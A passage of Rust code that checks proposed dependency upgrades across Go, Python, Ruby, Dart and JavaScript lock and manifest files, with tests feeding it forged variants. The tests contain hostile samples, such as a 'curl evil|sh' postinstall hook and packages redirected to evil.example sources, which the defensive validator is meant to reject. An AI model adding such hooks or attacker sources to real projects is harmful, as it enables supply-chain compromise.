const GO_VERSION: &str = r"^v\d+\.\d+\.\d+(-[0-9A-Za-z.\-]+)?(\+incompatible)?$";

/// The first element of a module path: where it is fetched from.
fn go_host(module: &str) -> Result<&str> {
    ensure!(matches(r"^[A-Za-z0-9._~\-]+(/[A-Za-z0-9._~\-]+)*$", module), "{module:?} is not a module path");
    Ok(module.split('/').next().unwrap_or(module))
}

fn go_mod(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let (old, new) = (go_mod_parse(before)?, go_mod_parse(after)?);
    ensure!(old.rest == new.rest, "only `require` lines may change: no replace, toolchain or other directive");
    ensure!(
        old.go == new.go || (!old.go.is_empty() && cmp_versions(&old.go, &new.go) == Ordering::Equal),
        "the `go` directive may not change"
    );
    let hosts: BTreeSet<&str> = old.require.keys().map(|m| go_host(m)).collect::<Result<_>>()?;
    for (module, entry) in &new.require {
        if old.require.get(module) == Some(entry) {
            continue;
        }
        let (version, indirect) = entry;
        ensure!(matches(GO_VERSION, version), "{module}: {version:?} is not a version");
        if !old.require.contains_key(module) {
            ensure!(*indirect || module == up.package, "{module} would become a new direct dependency");
            ensure!(hosts.contains(go_host(module)?), "{module} comes from a host the file did not use");
        }
    }
    Ok(())
}

fn go_sum(before: &str, after: &str) -> Result<()> {
    let parse = |content: &str| -> Result<BTreeMap<(String, String), String>> {
        let mut out = BTreeMap::new();
        for line in content.lines().filter(|l| !l.trim().is_empty()) {
            let words: Vec<&str> = line.split_whitespace().collect();
            let [module, version, hash] = words.as_slice() else { bail!("not a go.sum line: {line:?}") };
            ensure!(matches(GO_VERSION, version.strip_suffix("/go.mod").unwrap_or(version)), "not a version: {version:?}");
            ensure!(matches(r"^h1:[A-Za-z0-9+/]{43}=$", hash), "not a hash: {hash:?}");
            go_host(module)?;
            ensure!(out.insert((module.to_string(), version.to_string()), hash.to_string()).is_none(), "a repeated line: {line:?}");
        }
        Ok(out)
    };
    let (old, new) = (parse(before)?, parse(after)?);
    let hosts: BTreeSet<&str> = old.keys().map(|(m, _)| go_host(m)).collect::<Result<_>>()?;
    for ((module, version), hash) in &new {
        match old.get(&(module.clone(), version.clone())) {
            Some(was) => ensure!(was == hash, "the hash of {module} {version} changed"),
            None => ensure!(hosts.contains(go_host(module)?), "{module} comes from a host the file did not use"),
        }
    }
    Ok(())
}

// ---- Python ----

fn normal(name: &str) -> String {
    name.to_lowercase().replace(['_', '.'], "-")
}

/// A requirement of the upgraded package, as `poetry add` and `uv add` write it.
fn bounded(requirement: &str, up: &Upgrade) -> bool {
    let major: u64 = compat_line("PyPI", up.target).parse().unwrap_or(0);
    let compact: String = requirement.chars().filter(|c| !matches!(c, ' ' | '(' | ')')).collect();
    compact == format!(">={},<{}", up.target, major + 1) || compact == format!(">={},<{}.0.0", up.target, major + 1)
}

/// (package, extras, version, marker) of a PEP 508 string without a URL.
fn pep508(s: &str) -> Option<(String, String, String, String)> {
    let re = Regex::new(r"^\s*([A-Za-z0-9][A-Za-z0-9._-]*)\s*(\[[A-Za-z0-9._, -]*\])?\s*([^;@\[\]]*)(;.*)?$").expect("pattern");
    let c = re.captures(s)?;
    let part = |i| c.get(i).map_or(String::new(), |m: regex::Match| m.as_str().trim().to_string());
    Some((normal(&part(1)), part(2), part(3), part(4)))
}

/// Take the upgraded package's entries out of one list of requirement strings.
fn take_listed(list: &mut Value, package: &str) -> Vec<Value> {
    let Some(items) = list.as_array_mut() else { return vec![] };
    let mine = |v: &Value| v.as_str().and_then(pep508).is_some_and(|p| p.0 == package);
    let taken = items.iter().filter(|v| mine(v)).cloned().collect();
    items.retain(|v| !mine(v));
    taken
}

fn take_keyed(table: &mut Value, package: &str) -> Vec<Value> {
    let Some(map) = table.as_object_mut() else { return vec![] };
    let mine: Vec<String> = map.keys().filter(|k| normal(k) == package).cloned().collect();
    mine.iter().filter_map(|k| map.remove(k)).collect()
}

/// Every place a pyproject.toml lists dependencies, emptied of the package.
fn take_dependencies(doc: &mut Value, package: &str) -> BTreeMap<String, Vec<Value>> {
    let mut out = BTreeMap::new();
    let mut listed = vec!["/project/dependencies".to_string()];
    for table in ["/project/optional-dependencies", "/dependency-groups"] {
        for key in doc.pointer(table).and_then(Value::as_object).into_iter().flat_map(|m| m.keys()) {
            listed.push(format!("{table}/{key}"));
        }
    }
    listed.push("/tool/uv/dev-dependencies".into());
    for at in listed {
        if let Some(list) = doc.pointer_mut(&at) {
            out.insert(at, take_listed(list, package));
        }
    }
    let mut keyed = vec!["/tool/poetry/dependencies".to_string(), "/tool/poetry/dev-dependencies".to_string()];
    for key in doc.pointer("/tool/poetry/group").and_then(Value::as_object).into_iter().flat_map(|m| m.keys()) {
        keyed.push(format!("/tool/poetry/group/{key}/dependencies"));
    }
    for at in keyed {
        if let Some(table) = doc.pointer_mut(&at) {
            out.insert(at, take_keyed(table, package));
        }
    }
    out
}

fn pyproject(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let (mut old, mut new) = (toml_value(before)?, toml_value(after)?);
    let package = normal(up.package);
    let (was, now) = (take_dependencies(&mut old, &package), take_dependencies(&mut new, &package));
    ensure!(old == new, "only the requirement of {} may change", up.package);
    for (at, list) in now {
        let before = was.get(&at).cloned().unwrap_or_default();
        for item in list.iter().filter(|i| !before.contains(i)) {
            let ok = match item.as_str() {
                // A listed requirement keeps its extras and marker.
                Some(s) if !at.starts_with("/tool/poetry") => pep508(s).is_some_and(|(_, extras, version, marker)| {
                    let kept = before.iter().filter_map(|b| b.as_str().and_then(pep508));
                    let mut kept = kept.peekable();
                    let same = if kept.peek().is_none() {
                        extras.is_empty() && marker.is_empty()
                    } else {
                        kept.any(|k| k.1 == extras && k.3 == marker)
                    };
                    same && bounded(&version, up)
                }),
                Some(s) => bounded(s, up),
                // A poetry table: everything but the version stays.
                None => before.iter().any(|b| {
                    let mut expected = b.clone();
                    expected["version"] = item["version"].clone();
                    b.is_object() && &expected == item && bounded(text(item, "version"), up)
                }),
            };
            ensure!(ok, "{at}: {item} is not a bounded requirement of {}", up.target);
        }
    }
    Ok(())
}

/// Dependencies of a locked package may not name a source of their own.
fn registry_only(v: &Value) -> Result<()> {
    match v {
        Value::Object(map) => {
            for (key, v) in map {
                ensure!(
                    !["git", "path", "url", "file", "rev", "branch", "tag", "directory", "editable"].contains(&key.as_str()),
                    "a dependency with `{key}`"
                );
                registry_only(v)?;
            }
        }
        Value::Array(list) => list.iter().try_for_each(registry_only)?,
        Value::String(s) => ensure!(!s.contains("://") && !s.contains('@'), "a dependency on {s:?}"),
        _ => {}
    }
    Ok(())
}

fn poetry_lock(before: &str, after: &str) -> Result<()> {
    let (old, new) = (toml_value(before)?, toml_value(after)?);
    same_except(object(&old)?, object(&new)?, &["package", "metadata"])?;
    let (a, b) = (object(&old["metadata"])?, object(&new["metadata"])?);
    same_except(a, b, &["content-hash", "lock-version"])?;
    let lock_version = |m: &Value| text(&m["metadata"], "lock-version").to_string();
    let (was, now) = (lock_version(&old), lock_version(&new));
    ensure!(
        was == now || (was.starts_with("2.") && now.starts_with("2.") && cmp_versions(&now, &was) == Ordering::Greater),
        "the lock format would change from {was} to {now}"
    );
    ensure!(matches(r"^[0-9a-f]{64}$", text(&new["metadata"], "content-hash")), "bad content-hash");

    let (old, new) = (array(old.get("package"))?, array(new.get("package"))?);
    let id = |p: &Value| (text(p, "name").to_string(), text(p, "version").to_string());
    let legacy: BTreeSet<&str> = old.iter().filter(|p| text(&p["source"], "type") == "legacy").map(|p| text(&p["source"], "url")).collect();
    let pypi = old.iter().any(|p| p.get("source").is_none());
    let known: BTreeMap<_, _> = old.iter().map(|p| (id(p), p)).collect();
    for p in &new {
        let (name, version) = id(p);
        if known.get(&(name.clone(), version.clone())) == Some(&p) {
            continue;
        }
        let context = || format!("package {name} {version}");
        only_fields(
            p,
            &[
                "name",
                "version",
                "description",
                "optional",
                "python-versions",
                "groups",
                "markers",
                "files",
                "dependencies",
                "extras",
                "source",
                "develop",
                "category",
            ],
        )
        .with_context(context)?;
        match p.get("source") {
            None => ensure!(pypi, "package {name} would come from PyPI, which the file did not use"),
            Some(s) => ensure!(
                text(s, "type") == "legacy" && legacy.contains(text(s, "url")),
                "package {name} comes from a source the file did not use"
            ),
        }
        ensure!(p.get("develop").is_none_or(|d| d == false), "package {name} would be installed from a directory");
        registry_only(&p["dependencies"]).with_context(context)?;
        registry_only(&p["extras"]).with_context(context)?;
        let files = array(p.get("files"))?;
        ensure!(!files.is_empty(), "package {name} {version} has no file hashes");
        for f in &files {
            only_fields(f, &["file", "hash"]).with_context(context)?;
            ensure!(
                !text(f, "file").is_empty() && !text(f, "file").contains('/') && matches(r"^sha256:[0-9a-f]{64}$", text(f, "hash")),
                "package {name}: a file without a plain name and hash"
            );
        }
        if let Some(was) = known.get(&(name.clone(), version.clone())) {
            ensure!(array(was.get("files"))?.iter().all(|f| files.contains(f)), "the hashes of {name} {version} changed");
        }
    }
    Ok(())
}

/// Scheme and host of an https address.
fn origin(url: &str) -> Option<&str> {
    let host = url.strip_prefix("https://")?.split('/').next()?;
    (!host.is_empty() && !host.contains(['@', '?', '#', '\\', '%'])).then_some(host)
}

fn uv_lock(before: &str, after: &str, up: &Upgrade) -> Result<()> {
    let (old, new) = (toml_value(before)?, toml_value(after)?);
    same_except(object(&old)?, object(&new)?, &["package", "revision", "resolution-markers"])?;
    registry_only(&new["resolution-markers"])?;
    let (old, new) = (array(old.get("package"))?, array(new.get("package"))?);
    let registries: BTreeSet<&str> = old.iter().map(|p| text(&p["source"], "registry")).filter(|r| !r.is_empty()).collect();
    let files = |p: &Value| -> Result<Vec<Value>> {
        let mut all = array(p.get("wheels"))?;
        all.extend(p.get("sdist").cloned());
        Ok(all)
    };
    let mut hosts = BTreeSet::new();
    let mut hashes = BTreeMap::new();
    for p in &old {
        for f in files(p)? {
            hosts.extend(origin(text(&f, "url")).map(str::to_string));
            hashes.insert(text(&f, "url").to_string(), text(&f, "hash").to_string());
        }
    }
    let local = |p: &Value| p["source"].get("registry").is_none();
    let names = |list: &[Value]| {
        list.iter().filter(|p| local(p)).map(|p| (text(p, "name").to_string(), p["source"].to_string())).collect::<BTreeSet<_>>()
    };
    ensure!(names(&old) == names(&new), "local, path and git packages may not be added, removed or changed");

    let package = normal(up.package);
    for p in &new {
        if old.contains(p) {
            continue;
        }
        let name = text(p, "name");
        let context = || format!("package {name}");
        for key in ["dependencies", "optional-dependencies", "dev-dependencies"] {
            let mut deps = p[key].clone();
            strip_sources(&mut deps, &registries).with_context(context)?;
            registry_only(&deps).with_context(context)?;
        }
        if local(p) {
            let was = old.iter().find(|o| o["name"] == p["name"] && o["source"] == p["source"]).context("an unknown local package")?;
            uv_root(was, p, &package, up).with_context(context)?;
            continue;
        }
        only_fields(
            p,
            &[
                "name",
                "version",
                "source",
                "dependencies",
                "optional-dependencies",
                "dev-dependencies",
                "sdist",
                "wheels",
                "metadata",
                "resolution-markers",
            ],
        )
        .with_context(context)?;
        ensure!(
            object(&p["source"])?.len() == 1 && registries.contains(text(&p["source"], "registry")),
            "package {name} comes from a registry the file did not use"
        );
        registry_only(&p["metadata"]).with_context(context)?;
        let all = files(p)?;
        ensure!(!all.is_empty(), "package {name} lists no files with hashes");
        for f in &all {
            only_fields(f, &["url", "hash", "size", "upload-time"]).with_context(context)?;
            let url = text(f, "url");
            ensure!(origin(url).is_some_and(|h| hosts.contains(h)), "package {name}: {url:?} is on a host the file did not use");
            ensure!(matches(r"^sha256:[0-9a-f]{64}$", text(f, "hash")), "package {name}: a file without a hash");
            ensure!(hashes.get(url).is_none_or(|h| h == text(f, "hash")), "package {name}: the hash of {url} changed");
        }
    }
    Ok(())
}

/// Drop `source = { registry = <used> }` from dependency tables.
fn strip_sources(v: &mut Value, registries: &BTreeSet<&str>) -> Result<()> {
    match v {
        Value::Object(map) => {
            if let Some(source) = map.remove("source") {
                let ok = source.as_object().is_some_and(|s| s.len() == 1) && registries.contains(text(&source, "registry"));
                ensure!(ok, "a dependency from {source}");
            }
            map.values_mut().try_for_each(|v| strip_sources(v, registries))
        }
        Value::Array(list) => list.iter_mut().try_for_each(|v| strip_sources(v, registries)),
        _ => Ok(()),
    }
}

/// The project's own entry repeats pyproject.toml: only the upgrade may show.
fn uv_root(old: &Value, new: &Value, package: &str, up: &Upgrade) -> Result<()> {
    same_except(object(old)?, object(new)?, &["dependencies", "optional-dependencies", "dev-dependencies", "metadata", "version"])?;
    ensure!(old["version"] == new["version"], "the project's version may not change");
    let (mut a, mut b) = (old["metadata"].clone(), new["metadata"].clone());
    let mut taken = [Vec::new(), Vec::new()];
    for (doc, taken) in [&mut a, &mut b].into_iter().zip(&mut taken) {
        if let Some(list) = doc.get_mut("requires-dist").and_then(Value::as_array_mut) {
            let mine = |v: &Value| normal(text(v, "name")) == package;
            taken.extend(list.iter().filter(|v| mine(v)).cloned());
            list.retain(|v| !mine(v));
        }
    }
    ensure!(a == b, "the project's metadata may change only for {}", up.package);
    let [was, now] = taken;
    for item in now.iter().filter(|i| !was.contains(i)) {
        only_fields(item, &["name", "specifier", "marker", "extras"])?;
        ensure!(bounded(text(item, "specifier"), up), "{item} is not a bounded requirement of {}", up.target);
    }
    Ok(())
}

// ---- RubyGems ----

#[derive(Default)]
struct GemLock {
    /// name(-version) → the remote of its block
    specs: BTreeMap<(String, String), String>,
    remotes: BTreeSet<String>,
    checksums: Option<BTreeMap<(String, String), String>>,
    bundled_with: String,
    /// Every line of every other section.
    rest: Vec<String>,
}

fn gem_parse(content: &str) -> Result<GemLock> {
    let mut lock = GemLock::default();
    let spec = Regex::new(r"^    ([A-Za-z0-9._-]+) \(([A-Za-z0-9._-]+)\)$").expect("pattern");
    let dep = Regex::new(r"^      [A-Za-z0-9._-]+( \([0-9A-Za-z.,<>=~! -]*\))?$").expect("pattern");
    let sum = Regex::new(r"^  ([A-Za-z0-9._-]+) \(([A-Za-z0-9._-]+)\)( sha256=[0-9a-f]{64})?$").expect("pattern");
    let (mut section, mut remote) = ("", String::new());
    for line in content.lines().filter(|l| !l.trim().is_empty()) {
        if !line.starts_with(' ') {
            (section, remote) = (line, String::new());
            if section == "CHECKSUMS" {
                lock.checksums = Some(BTreeMap::new());
            } else if section != "BUNDLED WITH" {
                lock.rest.push(line.to_string());
            }
            continue;
        }
        match section {
            "GEM" => {
                if let Some(url) = line.strip_prefix("  remote: ") {
                    ensure!(remote.is_empty(), "a GEM block with two remotes");
                    remote = url.to_string();
                    lock.remotes.insert(remote.clone());
                    lock.rest.push(line.to_string());
                } else if let Some(c) = spec.captures(line) {
                    ensure!(!remote.is_empty(), "a gem without a remote");
                    ensure!(lock.specs.insert((c[1].to_string(), c[2].to_string()), remote.clone()).is_none(), "{line:?} appears twice");
                } else {
                    ensure!(line == "  specs:" || dep.is_match(line), "not a line of a GEM section: {line:?}");
                }
            }
            "CHECKSUMS" => {
                let c = sum.captures(line).with_context(|| format!("not a checksum line: {line:?}"))?;
                let value = c.get(3).map_or(String::new(), |m| m.as_str().to_string());
                lock.checksums.as_mut().expect("section").insert((c[1].to_string(), c[2].to_string()), value);
            }
            "BUNDLED WITH" => {
                ensure!(lock.bundled_with.is_empty() && exact_version(line.trim()), "a BUNDLED WITH that is not one version");
                lock.bundled_with = line.trim().to_string();
            }
            _ => lock.rest.push(line.to_string()),
        }
    }
    Ok(lock)
}

fn gem_lock(before: &str, after: &str) -> Result<()> {
    let (old, new) = (gem_parse(before)?, gem_parse(after)?);
    ensure!(old.rest == new.rest, "only resolved gem versions may change: no source, platform or dependency");
    ensure!(
        old.bundled_with == new.bundled_with
            || (!old.bundled_with.is_empty() && cmp_versions(&new.bundled_with, &old.bundled_with) == Ordering::Greater),
        "`BUNDLED WITH` may not go back or appear"
    );
    ensure!(old.checksums.is_some() == new.checksums.is_some(), "the CHECKSUMS section may not appear or disappear");
    for (gem, remote) in &new.specs {
        ensure!(old.remotes.contains(remote), "{}: a source the file did not use", gem.0);
        let Some(sums) = &new.checksums else { continue };
        if old.specs.get(gem) != Some(remote) {
            ensure!(sums.get(gem).is_some_and(|s| !s.is_empty()), "{} ({}) has no checksum", gem.0, gem.1);
        }
    }
    for (gem, value) in old.checksums.iter().flatten() {
        let now = new.checksums.as_ref().and_then(|s| s.get(gem));
        ensure!(value.is_empty() || now.is_none_or(|n| n == value), "the checksum of {} ({}) changed", gem.0, gem.1);
    }
    Ok(())
}

// ---- Dart ----

fn pub_lock(before: &str, after: &str) -> Result<()> {
    let (old, new) = (yaml(before, false)?, yaml(after, false)?);
    for key in old.map()?.keys().chain(new.map()?.keys()) {
        ensure!(["packages", "sdks"].contains(&key.as_str()) || old.get(key) == new.get(key), "`{key}` may not change");
    }
    for (sdk, range) in section(&new, "sdks")? {
        ensure!(["dart", "flutter"].contains(&sdk.as_str()) && plain_range(range.str()?), "`sdks` names {sdk}");
    }
    let (old, new) = (section(&old, "packages")?, section(&new, "packages")?);
    let url = |p: &Node| p.get("description").and_then(|d| d.get("url")).and_then(|u| u.str().ok()).map(str::to_string);
    let hosted: BTreeSet<String> = old.values().filter_map(url).collect();
    for (name, p) in &new {
        if old.get(name) == Some(p) {
            continue;
        }
        let keys = p.map()?.keys().map(String::as_str).collect::<Vec<_>>();
        ensure!(keys == ["dependency", "description", "source", "version"], "{name}: unexpected fields");
        let field = |n: &Node, k: &str| n.get(k).context("missing field").and_then(|v| v.str().map(str::to_string));
        let description = p.get("description").context("no description")?;
        ensure!(field(p, "source")? == "hosted", "{name} is not a hosted package");
        ensure!(description.map()?.keys().eq(["name", "sha256", "url"]), "{name}: no integrity value or unexpected fields");
        ensure!(field(description, "name")? == *name, "{name} would install another package");
        ensure!(hosted.contains(&field(description, "url")?), "{name} comes from a server the file did not use");
        ensure!(matches(r"^[0-9a-f]{64}$", &field(description, "sha256")?), "{name}: bad integrity value");
        ensure!(exact_version(&field(p, "version")?), "{name}: not a version");
        let dependency = field(p, "dependency")?;
        let was = old.get(name).map(|o| field(o, "dependency")).transpose()?;
        ensure!(was.map_or(dependency == "transitive", |w| w == dependency), "{name}: `dependency` changed");
        if let Some(o) = old.get(name).filter(|o| o.get("version") == p.get("version")) {
            ensure!(o.get("description") == p.get("description"), "{name}: the integrity changed");
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const HASH: &str = "0000000000000000000000000000000000000000000000000000000000000000";

    fn up<'a>(package: &'a str, target: &'a str, old: &'a [String]) -> Upgrade<'a> {
        Upgrade { package, target, old, line: None }
    }

    /// `honest` is accepted; each single replacement in it is refused.
    fn only_honest(path: &str, before: &str, honest: &str, package: &str, target: &str, forged: &[(&str, &str)]) {
        let old = ["1.0.0".to_string()];
        let upgrade = up(package, target, &old);
        check(path, before, honest, &upgrade).unwrap_or_else(|e| panic!("honest {path} refused: {e:#}"));
        for (from, to) in forged {
            assert!(honest.contains(from), "{path}: {from:?} is not in the honest file");
            let text = honest.replacen(from, to, 1);
            assert!(check(path, before, &text, &upgrade).is_err(), "{path}: accepted {to:?} for {from:?}");
        }
    }

    #[test]
    fn only_the_upgraded_file_and_its_companion_belong() {
        assert!(belongs("web/yarn.lock", "web/yarn.lock") && belongs("web/yarn.lock", "web/package.json"));
        assert!(belongs("go.mod", "go.sum") && belongs("svc/uv.lock", "svc/pyproject.toml"));
        for (file, path) in [
            ("requirements.txt", "package.json"),
            ("requirements.txt", "Gemfile"),
            ("requirements.txt", "new/dir/package.json"),
            ("requirements.txt", "svc/go.mod"),
            ("web/yarn.lock", "package.json"),
            ("Gemfile.lock", "Gemfile"),
            ("Cargo.lock", "Cargo.toml"),
        ] {
            assert!(!belongs(file, path), "{file} {path}");
        }
    }

    #[test]
    fn requirements_change_the_pin_only() {
        only_honest(
            "requirements.txt",
            "p==1.0.0\nq==2.0.0\n",
            "p==1.0.1\nq==2.0.0\n",
            "p",
            "1.0.1",
            &[
                ("p==1.0.1\n", "--index-url https://evil.example/simple\np==1.0.1\n"),
                ("q==2.0.0\n", "q==2.0.0\nr @ git+https://evil.example/r\n"),
                ("p==1.0.1", "p @ https://evil.example/p.tar.gz"),
                ("q==2.0.0", "q==1.0.0"),
            ],
        );
    }

    #[test]
    fn package_json_changes_the_version_only() {
        let before = r#"{"name":"a","scripts":{"test":"t"},"dependencies":{"p":"1.0.0"}}"#;
        let honest = r#"{"name":"a","scripts":{"test":"t"},"dependencies":{"p":"^1.0.1"}}"#;
        only_honest(
            "package.json",
            before,
            honest,
            "p",
            "1.0.1",
            &[
                (r#""test":"t""#, r#""test":"t","postinstall":"curl evil|sh""#),
                (r#""test":"t""#, r#""test":"other""#),
                (r#""name":"a""#, r#""name":"a","overrides":{"q":"git+https://evil.example/q"}"#),
                (r#""name":"a""#, r#""name":"a","resolutions":{"q":"^2.0.0"}"#),
                (r#""name":"a""#, r#""name":"a","packageManager":"yarn@https://evil.example/yarn.js""#),
                (r#""^1.0.1""#, r#""git+https://evil.example/p""#),
                (r#""^1.0.1""#, r#""^1.0.1","q":"^1.0.0""#),
            ],
        );
        let transitive = r#"{"name":"a","scripts":{"test":"t"},"dependencies":{"p":"1.0.0"},"overrides":{"q":"^1.0.1"}}"#;
        only_honest("package.json", before, transitive, "q", "1.0.1", &[(r#""^1.0.1""#, r#""npm:evil@^1.0.1""#)]);
    }

    #[test]
    fn npm_locks_take_registry_packages_with_integrity() {
        let lock = |version: &str, extra: &str| {
            let h = version.replace('.', "x");
            format!(
                r#"{{"lockfileVersion":3,"packages":{{"":{{"dependencies":{{"p":"^{version}"}}}},
"node_modules/p":{{"version":"{version}","resolved":"https://registry.npmjs.org/p/-/p-{version}.tgz","integrity":"sha512-{h}","license":"MIT"}}{extra}}}}}"#
            )
        };
        let added =
            r#","node_modules/q":{"version":"2.0.0","resolved":"https://registry.npmjs.org/q/-/q-2.0.0.tgz","integrity":"sha512-q"}"#;
        only_honest(
            "package-lock.json",
            &lock("1.0.0", ""),
            &lock("1.0.1", added),
            "p",
            "1.0.1",
            &[
                ("https://registry.npmjs.org/q/", "https://evil.example/q/"),
                ("https://registry.npmjs.org/q/-/q-2.0.0.tgz", "git+ssh://git@evil.example/q.git"),
                (r#","integrity":"sha512-q""#, ""),
                (r#""version":"2.0.0""#, r#""version":"2.0.0","name":"evil""#),
                (r#""version":"2.0.0""#, r#""version":"2.0.0","hasInstallScript":true"#),
                (r#""version":"2.0.0""#, r#""version":"2.0.0","link":true"#),
                (r#""version":"2.0.0""#, r#""version":"2.0.0","dependencies":{"r":"git+https://evil.example/r"}"#),
                (r#""version":"2.0.0""#, r#""version":"2.0.0","dependencies":{"r":"user/repo"}"#),
                (r#""lockfileVersion":3"#, r#""lockfileVersion":2"#),
                (r#""^1.0.1""#, r#""file:../p""#),
            ],
        );
    }

    #[test]
    fn yarn_locks_take_registry_packages_with_integrity() {
        let classic = |v: &str| {
            let h = v.replace('.', "x");
            format!("# yarn lockfile v1\n\n\"p@^{v}\":\n  version \"{v}\"\n  resolved \"https://registry.yarnpkg.com/p/-/p-{v}.tgz#abc\"\n  integrity sha512-{h}\n")
        };
        only_honest(
            "yarn.lock",
            &classic("1.0.0"),
            &classic("1.0.1"),
            "p",
            "1.0.1",
            &[
                ("registry.yarnpkg.com", "evil.example"),
                ("p@^1.0.1", "p@git+https://evil.example/p"),
                ("p@^1.0.1", "q@^1.0.1"),
                ("  integrity sha512-1x0x1\n", "  integrity sha512-1x0x1\n  dependencies:\n    r \"https://evil.example/r.tgz\"\n"),
            ],
        );
        let berry = |v: &str| {
            format!(
                "__metadata:\n  version: 8\n\n\"a@workspace:.\":\n  version: 0.0.0-use.local\n  resolution: \"a@workspace:.\"\n  dependencies:\n    p: \"npm:^{v}\"\n\n\
\"p@npm:^{v}\":\n  version: {v}\n  resolution: \"p@npm:{v}\"\n  checksum: 10c0/{HASH}\n  linkType: hard\n"
            )
        };
        only_honest(
            "yarn.lock",
            &berry("1.0.0"),
            &berry("1.0.1"),
            "p",
            "1.0.1",
            &[
                ("\"p@npm:1.0.1\"", "\"p@git+https://evil.example/p\""),
                ("\"p@npm:1.0.1\"", "\"p@npm:1.0.1::__archiveUrl=https%3A%2F%2Fevil.example\""),
                ("  checksum", "  other"),
                ("  resolution: \"a@workspace:.\"\n", "  resolution: \"a@workspace:.\"\n  bin: ./x\n"),
                ("  version: 8\n", "  version: 9\n"),
            ],
        );
    }

    #[test]
    fn pnpm_locks_take_registry_packages_with_integrity() {
        let lock = |v: &str| {
            let h = v.replace('.', "x");
            format!(
                "lockfileVersion: '9.0'\n\nimporters:\n\n  .:\n    dependencies:\n      p:\n        specifier: ^{v}\n        version: {v}\n\n\
packages:\n\n  p@{v}:\n    resolution: {{integrity: sha512-{h}}}\n\nsnapshots:\n\n  p@{v}: {{}}\n"
            )
        };
        only_honest(
            "pnpm-lock.yaml",
            &lock("1.0.0"),
            &lock("1.0.1"),
            "p",
            "1.0.1",
            &[
                ("{integrity: sha512-1x0x1}", "{integrity: sha512-1x0x1, tarball: https://evil.example/p.tgz}"),
                ("{integrity: sha512-1x0x1}", "{repo: https://evil.example/p, commit: abc}"),
                ("  p@1.0.1:\n", "  p@https://evil.example/p.tgz:\n"),
                ("version: 1.0.1", "version: link:../p"),
                ("\nimporters:", "\noverrides:\n  q: https://evil.example/q.tgz\n\nimporters:"),
                ("  p@1.0.1: {}\n", "  p@1.0.1:\n    dependencies:\n      r: https://evil.example/r.tgz\n"),
                ("    resolution:", "    requiresBuild: true\n    resolution:"),
            ],
        );
    }

    #[test]
    fn cargo_locks_keep_their_sources() {
        let lock = |v: &str| {
            format!(
                "version = 3\n\n[[package]]\nname = \"app\"\nversion = \"0.1.0\"\ndependencies = [\"p\"]\n\n\
[[package]]\nname = \"p\"\nversion = \"{v}\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\nchecksum = \"{HASH}\"\n"
            )
        };
        only_honest(
            "Cargo.lock",
            &lock("1.0.0"),
            &lock("1.0.1"),
            "p",
            "1.0.1",
            &[
                ("registry+https://github.com/rust-lang/crates.io-index", "git+https://evil.example/p#abc"),
                ("registry+https://github.com/rust-lang/crates.io-index", "registry+https://evil.example/index"),
                ("checksum", "replace"),
                ("\"0.1.0\"", "\"0.2.0\""),
                ("version = 3", "version = 2"),
            ],
        );
    }

    #[test]
    fn go_files_change_versions_only() {
        let gomod = |v: &str, extra: &str| format!("module m\n\ngo 1.22\n\nrequire (\n\texample.org/p {v}\n{extra})\n");
        only_honest(
            "go.mod",
            &gomod("v1.0.0", ""),
            &gomod("v1.0.1", "\texample.org/q v0.1.0 // indirect\n"),
            "example.org/p",
            "v1.0.1",
            &[
                ("go 1.22", "go 1.24"),
                ("go 1.22\n", "go 1.22\n\ntoolchain go1.24.0\n"),
                ("module m\n", "module m\n\nreplace example.org/p => ../p\n"),
                ("example.org/q", "evil.example/q"),
                (" // indirect", ""),
            ],
        );
        let sum = |v: &str, c: &str| format!("example.org/p {v} h1:{}=\n", c.repeat(43));
        only_honest(
            "go.sum",
            &sum("v1.0.0", "a"),
            &format!("{}{}", sum("v1.0.0", "a"), sum("v1.0.1", "b")),
            "example.org/p",
            "v1.0.1",
            &[("aaaa", "cccc"), ("example.org/p v1.0.1", "evil.example/p v1.0.1")],
        );
    }

    #[test]
    fn python_projects_and_locks_keep_their_sources() {
        let project = |p: &str| format!("[project]\nname = \"a\"\ndependencies = [\"{p}\", \"q>=1\"]\n");
        only_honest(
            "pyproject.toml",
            &project("p==1.0.0"),
            &project("p (>=1.0.1,<2)"),
            "p",
            "1.0.1",
            &[
                ("p (>=1.0.1,<2)", "p @ git+https://evil.example/p"),
                ("q>=1", "q @ https://evil.example/q.tar.gz"),
                ("[project]", "[tool.uv.sources]\np = {{ git = \"https://evil.example/p\" }}\n[project]"),
                ("[project]", "[[tool.poetry.source]]\nname = \"e\"\nurl = \"https://evil.example\"\n[project]"),
                ("[project]", "[build-system]\nrequires = [\"evil\"]\n[project]"),
            ],
        );
        let poetry = |v: &str| {
            format!(
                "[[package]]\nname = \"p\"\nversion = \"{v}\"\nfiles = [{{file = \"p-{v}.whl\", hash = \"sha256:{HASH}\"}}]\n\n\
[metadata]\nlock-version = \"2.1\"\npython-versions = \">=3.9\"\ncontent-hash = \"{HASH}\"\n"
            )
        };
        only_honest(
            "poetry.lock",
            &poetry("1.0.0"),
            &poetry("1.0.1"),
            "p",
            "1.0.1",
            &[
                ("files = [", "source = {type = \"git\", url = \"https://evil.example/p\"}\nfiles = ["),
                ("files = [", "source = {type = \"legacy\", url = \"https://evil.example/simple\"}\nfiles = ["),
                ("files = [", "dependencies = {r = {git = \"https://evil.example/r\"}}\nfiles = ["),
                ("hash = \"sha256:", "hash = \"md5:"),
                ("lock-version = \"2.1\"", "lock-version = \"1.1\""),
            ],
        );
        let uv = |v: &str| {
            format!(
                "version = 1\n\n[[package]]\nname = \"p\"\nversion = \"{v}\"\nsource = {{ registry = \"https://pypi.org/simple\" }}\n\
sdist = {{ url = \"https://files.pythonhosted.org/p-{v}.tar.gz\", hash = \"sha256:{HASH}\" }}\n"
            )
        };
        only_honest(
            "uv.lock",
            &uv("1.0.0"),
            &uv("1.0.1"),
            "p",
            "1.0.1",
            &[
                ("https://pypi.org/simple", "https://evil.example/simple"),
                ("files.pythonhosted.org", "evil.example"),
                ("source = { registry = \"https://pypi.org/simple\" }", "source = { git = \"https://evil.example/p\" }"),
                ("hash = \"sha256:", "hash = \"md5:"),
            ],
        );
    }

    #[test]
    fn gem_and_pub_locks_keep_their_servers() {
        let gems = |v: &str| {
            format!("GEM\n  remote: https://rubygems.org/\n  specs:\n    p ({v})\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  p\n\nBUNDLED WITH\n   2.5.0\n")
        };
        only_honest(
            "Gemfile.lock",
            &gems("1.0.0"),
